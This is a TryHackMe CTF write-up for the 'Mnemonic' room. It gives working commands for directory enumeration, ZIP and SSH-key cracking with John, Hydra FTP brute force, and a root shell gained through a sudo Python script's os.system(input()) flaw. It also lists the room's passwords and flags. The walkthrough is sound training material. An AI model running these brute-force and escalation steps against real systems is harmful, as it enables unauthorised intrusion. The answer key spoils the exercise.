---
tags:
  - CTF
  - TryHackMe
  - writeup
  - brute-force
  - code-analysis
  - ftp
  - image-encryption
  - john
  - linux
  - mnemonic
  - privesc
  - ssh
  - sudo
  - mnemonic-image-encryption
  - sudo-script-abuse
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{a5f82a00e2feee3465249b855be71c01}
  user: THM{a5f82a00e2feee3465249b855be71c01}
  root: THM{2a4825f50b0c16636984b448669b0586}
---

# Mnemonic — TryHackMe

## Room Info
- **Platform:** TryHackMe
- **Difficulty:** Medium
- **Category:** Brute Force / FTP / Mnemonic Image Encryption / Sudo Script Abuse
- **Link:** https://tryhackme.com/r/room/mnemonic
- **Creator:** villwocki

---

## Summary

Multi-stage Linux box that chains web enumeration, ZIP cracking, FTP brute-force, SSH key cracking, a custom image-based encryption scheme, and sudo script abuse. Web enumeration reveals `/webmasters/backups/backups.zip` (password-protected). Cracking the ZIP yields a note with the FTP username `ftpuser`. Hydra brute-forces the FTP password (`love4ever`). Inside FTP, `data-4` contains an `id_rsa` key and a note referencing user `james`. The id_rsa passphrase (`bluelove`) is cracked via ssh2john + John. SSH as james reveals a `6450.txt` file with numeric strings and a note about "Mnemonic" image-based encryption for user `condor`. Base64-encoded directory names in condor's home decode to a YouTube thumbnail URL (the encryption key image) and the user flag. The Mnemonic GitHub tool decrypts `6450.txt` using the image, yielding condor's password (`pasificbell1981`). Condor has sudo access to a Python script with a code analysis flaw that spawns a root shell.

---

## Flags

| Question | Answer |
|----------|--------|
| How many open ports? | `3` |
| SSH port number | `1337` |
| Name of the secret file | `backups.zip` |
| FTP username | `ftpuser` |
| FTP password | `love4ever` |
| SSH username | `james` |
| SSH password | `bluelove` |
| Condor password | `pasificbell1981` |
| User flag | `THM{a5f82a00e2feee3465249b855be71c01}` |
| Root flag | `THM{2a4825f50b0c16636984b448669b0586}` |

---

## Enumeration

### Port Scan

```bash
nmap -sC -sV -p- <TARGET_IP>
```

```
21/tcp   open  ftp    vsftpd 3.0.3
80/tcp   open  http   Apache httpd 2.4.29 (Ubuntu)
1337/tcp open  ssh    OpenSSH 7.6p1 Ubuntu
```

FTP anonymous login is **not** enabled. SSH on non-standard port 1337.

### Web Enumeration

```bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt
```

`robots.txt` reveals `/webmasters/*` is disallowed. Recursive directory brute-forcing:

```bash
gobuster dir -u http://<TARGET_IP>/webmasters -w /usr/share/wordlists/dirb/common.txt
# Discovers /webmasters/admin, /webmasters/backups

gobuster dir -u http://<TARGET_IP>/webmasters/backups -w /usr/share/wordlists/dirb/common.txt -x zip,txt,bak
# Discovers backups.zip
```

### ZIP Cracking

```bash
wget http://<TARGET_IP>/webmasters/backups/backups.zip

fcrackzip -D -p /usr/share/wordlists/rockyou.txt -u backups.zip
# or
zip2john backups.zip > ziphash.txt
john ziphash.txt --wordlist=/usr/share/wordlists/rockyou.txt

unzip backups.zip
cat backups/note.txt
```

```
@vill
James new ftp username: ftpuser
we have to work hard
```

---

## FTP Enumeration

### Brute-Force FTP Password

```bash
hydra -l ftpuser -P /usr/share/wordlists/rockyou.txt ftp://<TARGET_IP>
# [21][ftp] login: ftpuser   password: love4ever
```

### FTP Access

```bash
ftp <TARGET_IP>
# Login: ftpuser / love4ever
```

Multiple `data-*` directories (data-1 through data-10). Only `data-4` contains files:

```
ftp> cd data-4
ftp> ls
  id_rsa
  not.txt
ftp> get id_rsa
ftp> get not.txt
```

`not.txt` confirms james changed the FTP password, indicating james is likely the SSH user and the `id_rsa` key belongs to him.

---

## SSH as james

### Crack id_rsa Passphrase

The id_rsa key is encrypted (passphrase-protected):

```bash
chmod 600 id_rsa
ssh -i id_rsa james@<TARGET_IP> -p 1337
# Prompts for passphrase

# Crack it
python3 /usr/share/john/ssh2john.py id_rsa > id_rsa_hash.txt
john id_rsa_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
# Password: bluelove
```

### SSH Login

```bash
ssh -i id_rsa james@<TARGET_IP> -p 1337
# Passphrase: bluelove
```

> [!warning] Timed Session
> The SSH session has a countdown timer (wall messages) that terminates the connection. Work quickly or reconnect. The `cd` command may also be restricted.

### james Home Directory

```bash
ls -la /home/james/
# 6450.txt        — numeric strings (Mnemonic encrypted data)
# noteforjames.txt — note about Mnemonic encryption
```

```
noteforjames.txt:
@vill
james i found a new encryption
İmage based name is Mnemonic
I created the condor password.
don't forget the beers on saturday
```

`6450.txt` contains space-separated numbers that are pixel positions for Mnemonic decryption.

---

## Lateral Movement -- james → condor (Mnemonic Decryption)

### Finding the Encryption Image

Condor's home directory has world-readable permissions but no execute permission (can't `cd` into it, but can read filenames):

```bash
ls /home/condor/
# aHR0cHM6Ly9pLnl0aW1nLmNvbS92aS9LLTk2Sm1DMkFrRS9tYXhyZXNkZWZhdWx0LmpwZw==
# 'VEhNe2E1ZjgyYTAwZTJmZWVlMzQ2NTI0OWI4NTViZTcxYzAxfQ=='
```

Base64 decode the directory names:

```bash
echo "aHR0cHM6Ly9pLnl0aW1nLmNvbS92aS9LLTk2Sm1DMkFrRS9tYXhyZXNkZWZhdWx0LmpwZw==" | base64 -d
# https://i.ytimg.com/vi/K-96JmC2AkE/maxresdefault.jpg

echo "VEhNe2E1ZjgyYTAwZTJmZWVlMzQ2NTI0OWI4NTViZTcxYzAxfQ==" | base64 -d
# THM{a5f82a00e2feee3465249b855be71c01}  ← USER FLAG
```

> [!tip] Base64 Directory Names
> Even when you can't `cd` into a directory, you can still read the directory listing via `ls`. Base64-encoded filenames/directories are a common CTF pattern for hiding data in plain sight.

### Mnemonic Decryption

Download the image and use the [Mnemonic GitHub tool](https://github.com/MustafaTanguner/Mnemonic):

```bash
wget https://i.ytimg.com/vi/K-96JmC2AkE/maxresdefault.jpg

git clone https://github.com/MustafaTanguner/Mnemonic.git
cd Mnemonic
pip3 install colored opencv-python
python3 Mnemonic.py
```

Provide:
1. **Image file**: `maxresdefault.jpg`
2. **Action**: Decrypt (option 2)
3. **Decryption file**: `6450.txt`

Output: `pasificbell1981`

### SSH as condor

```bash
ssh condor@<TARGET_IP> -p 1337
# Password: pasificbell1981
```

---

## Privilege Escalation -- condor → root (Sudo Script Abuse)

### Sudo Check

```bash
sudo -l
# (ALL : ALL) /usr/bin/python3 /bin/examplecode.py
```

### Code Analysis

The Python script `/bin/examplecode.py` has a menu system. In the quit option (select `0`), there's a hidden code path:

```python
if select == 0:
    time.sleep(1)
    ex = str(input("are you sure you want to quit ? yes : "))
    
    if ex == ".":
        print(os.system(input("\nRunning....")))
    if ex == "yes " or "y":
        sys.exit()
```

When prompted "are you sure you want to quit?", entering a **period** (`.`) instead of "yes" triggers `os.system(input())`, which executes arbitrary commands as root.

### Exploitation

```bash
sudo /usr/bin/python3 /bin/examplecode.py
```

```
Select: 0
are you sure you want to quit ? yes : .
Running..../bin/bash
```

```
root@mnemonic:~# id
uid=0(root) gid=0(root) groups=0(root)
```

### Root Flag

```bash
cat /root/root.txt
# THM{2a4825f50b0c16636984b448669b0586}
```

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| FTP anonymous login | Not enabled on this box |
| Steganography on maxresdefault.jpg | Not standard stego, it's Mnemonic pixel-position encryption |
| `cd` into condor's home | Execute permission denied, but `ls` still works |
| Standard id_rsa SSH login (no passphrase) | Key is encrypted, requires passphrase cracking |
| Using `cd` command as james | Command may be restricted in the timed session |

---

## Bad Habits This Room Catches

> [!danger] **Recursive Gobuster — Don't Stop at the First Directory**
> The attack chain starts at `/webmasters`, but the ZIP file is at `/webmasters/backups/backups.zip` — two levels deep. Most beginners run gobuster once on the root, find `/webmasters`, and try to interact with it directly. Running gobuster *again* on each discovered directory is how you find the nested treasure. Build the habit: every new directory gets its own scan with file extensions (`-x zip,txt,bak,php`).

> [!danger] **`ls /home/<other_users>/` — Enumerate Other Users' Home Directories Even Without Execute Permission**
> Condor's home directory has read-only permissions (no execute), so you can't `cd` into it — but you *can* `ls` it. The directory listing reveals base64-encoded directory names that decode to the user flag and the encryption key image URL. Most people see "Permission denied" from `cd` and assume the directory is locked. Read permission and execute permission are different — always try `ls` separately.

> [!danger] **Read the Source Code of Every Sudo Script**
> Condor has `sudo` access to `/bin/examplecode.py`. The hidden escalation is a single character: entering `.` at a quit prompt triggers `os.system(input())`. If you run the script, see a menu, select quit, type "yes," and exit — you've walked right past root access. Always `cat` the script and read every code path before interacting with it. The dangerous path is never the obvious one.

---

## Don't Walk Into This

> [!warning] **Running Steganography Tools on the YouTube Thumbnail**
> The image `maxresdefault.jpg` is referenced via a YouTube URL. The instinct is "image in a CTF = steganography" and to run `steghide`, `binwalk`, or `exiftool`. But this image is an encryption key for the Mnemonic tool, not a stego container. The clue is the `noteforjames.txt` file explicitly naming "Mnemonic" and "image-based encryption." Read the notes before reaching for tools — the room tells you what the image is for.

> [!warning] **`su` with New Credentials in Your Only Shell (No Safety Net)**
> After cracking the SSH key passphrase and logging in as `james`, you're on a timed session with wall messages counting down. If you `su` to another user and the password is wrong, or the session timer kills your connection mid-command, you lose access and have to re-crack the SSH entry. Always start `tmux` or `screen` first, or open a second SSH session, before testing `su` with new credentials. One shell is no shells if it dies.

> [!warning] **Ignoring Timed Session Warnings and Working Slowly**
> The SSH session as `james` has an active countdown timer. The instinct is to enumerate carefully and methodically, but the clock is ticking. The correct approach is to immediately grab everything from the home directory (`cat *`, `ls -la`), exfiltrate files to your attacker machine (`scp` or `nc`), and do analysis locally. Don't enumerate *on* the box when the box is trying to kick you off — exfiltrate first, analyze second.

---

## Key Lessons

> [!tip] Recursive Gobuster
> When initial enumeration finds a directory like `/webmasters`, always run gobuster recursively on subdirectories. The chain here was `/webmasters` → `/webmasters/backups` → `backups.zip`.

> [!tip] Mnemonic Image Encryption
> A niche encryption technique that uses pixel positions in an image to encode/decode data. The [GitHub tool](https://github.com/MustafaTanguner/Mnemonic) by MustafaTanguner handles it. If you encounter files with long numeric strings and references to "image-based encryption," this is likely the tool you need.

> [!tip] ssh2john for Encrypted Keys
> Always try `ssh2john` + John when an id_rsa key prompts for a passphrase. Many CTF passphrases are in rockyou.

> [!tip] Read-Only Directory Permissions (r-- without x)
> A directory with read but no execute permission (`drwxr--r--`) lets you `ls` the contents but not `cd` into it or access files inside. However, the directory listing itself can contain valuable information (like base64-encoded names).

> [!tip] Code Analysis on Sudo Scripts
> When `sudo -l` shows a specific Python script, always read the source. Look for hidden code paths, input-to-execution chains, or logic flaws. Here, entering `.` at a prompt triggers `os.system(input())`, which is a direct root shell. The `.` is easy to miss if you just glance at the code.

> [!tip] Timed SSH Sessions
> Some CTF boxes implement session timeouts via wall messages and cron-based kill scripts. If your session gets terminated, just reconnect. Work efficiently and use `find` commands to locate flags quickly rather than manually browsing.

---


---

## Lessons Learned

**Rabbit holes are part of the process** — documenting what didn't work is as valuable as what did.

**Privilege escalation** — always enumerate SUID binaries, sudo permissions, and cron jobs systematically.

**SSH key hygiene** — private keys with weak permissions or left in accessible locations enable lateral movement.

**Cloud enumeration** — start with identity and permissions. Even Reader access can reveal sensitive configurations and attack paths.

## Tools Used

- `nmap`, `gobuster`/`ffuf`
- `fcrackzip` / `zip2john` + `john` (ZIP cracking)
- `hydra` (FTP brute-force)
- `ssh2john` + `john` (id_rsa passphrase cracking)
- [Mnemonic](https://github.com/MustafaTanguner/Mnemonic) (image-based decryption)
- `ftp`, `ssh`
- CyberChef (base64 decoding)

---

## Tags

#ctf #thm #tryhackme #ftp #brute-force #ssh #john #mnemonic #image-encryption #sudo #code-analysis #privesc #linux

---

*TryHackMe — Mnemonic | Pwned*
